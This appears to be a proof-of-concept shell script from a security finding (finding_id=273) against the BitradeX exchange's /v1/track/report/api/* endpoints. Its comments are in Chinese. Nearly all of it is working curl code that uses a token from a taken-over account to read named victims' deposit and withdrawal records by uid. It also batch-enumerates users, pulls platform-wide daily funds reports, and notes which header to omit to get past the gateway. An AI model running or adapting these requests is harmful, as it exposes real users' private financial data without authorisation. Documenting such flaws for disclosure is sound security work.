# BitradeX /v1/track/report/api/* 越权（IDOR / broken access control）
# finding_id=273 @ task#7，2026-11-04 实测
# 前置：任一普通用户 accessToken（JWT）；移动端 UA；device: app；lang: en；不要带 user-id 头
# 说明：TOKEN 已脱敏，实测时使用任务内接管账户 uid 71756264022 的 token

BASE="https://app.bitradex.ai"     # www.bitradex.ai 同样可用
TOKEN="<REDACTED>"
UA="Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
SELF=71756264022                    # 我方账户 uid（基线）
OTHER1=79623283352                  # 受害者 A
OTHER2=71901469787                  # 受害者 B

req() { curl -sk --noproxy '*' -H "User-Agent: $UA" -H "Authorization: Bearer $TOKEN" \
        -H 'device: app' -H 'lang: en' "$@"; }

# 0) 基线：读自己，确认接口按 userId 回表
echo '--- self ---'
req "$BASE/v1/track/report/api/user?userId=$SELF"

# 1) 单查他人：A 的 token 读 B 的充值/提现/净充值（归属校验缺失）
echo '--- other A ---'
req "$BASE/v1/track/report/api/user?userId=$OTHER1"

echo '--- other B ---'
req "$BASE/v1/track/report/api/user?userId=$OTHER2"

# 2) 批量：一次取多个他人 uid，可规模化枚举资金流水
echo '--- batch ---'
req "$BASE/v1/track/report/api/users?userIds=$OTHER1,$OTHER2"

# 3) 团队 / 成员维度（同前缀，同样只校验登录态）
# req "$BASE/v1/track/report/api/team?userId=$OTHER1"
# req "$BASE/v1/track/report/api/member?userId=$OTHER1"

# 4) 后台数据面：全平台按日充值/提现/净充值日报
echo '--- platform daily ---'
req "$BASE/v1/track/report/api/cobo?current=1&size=10"

# 5) 阴性对照
#  5a 不存在的 uid -> 200 {"code":0,"msg":"Success.","data":null}
# req "$BASE/v1/track/report/api/user?userId=99999999999"
#  5b 不带 Authorization -> {"code":401,"msg":"Token expire."}
# curl -sk --noproxy '*' -H "User-Agent: $UA" "$BASE/v1/track/report/api/user?userId=$SELF"
#  5c 带 user-id 头 -> 网关 499 Illegal request（反例，勿带）
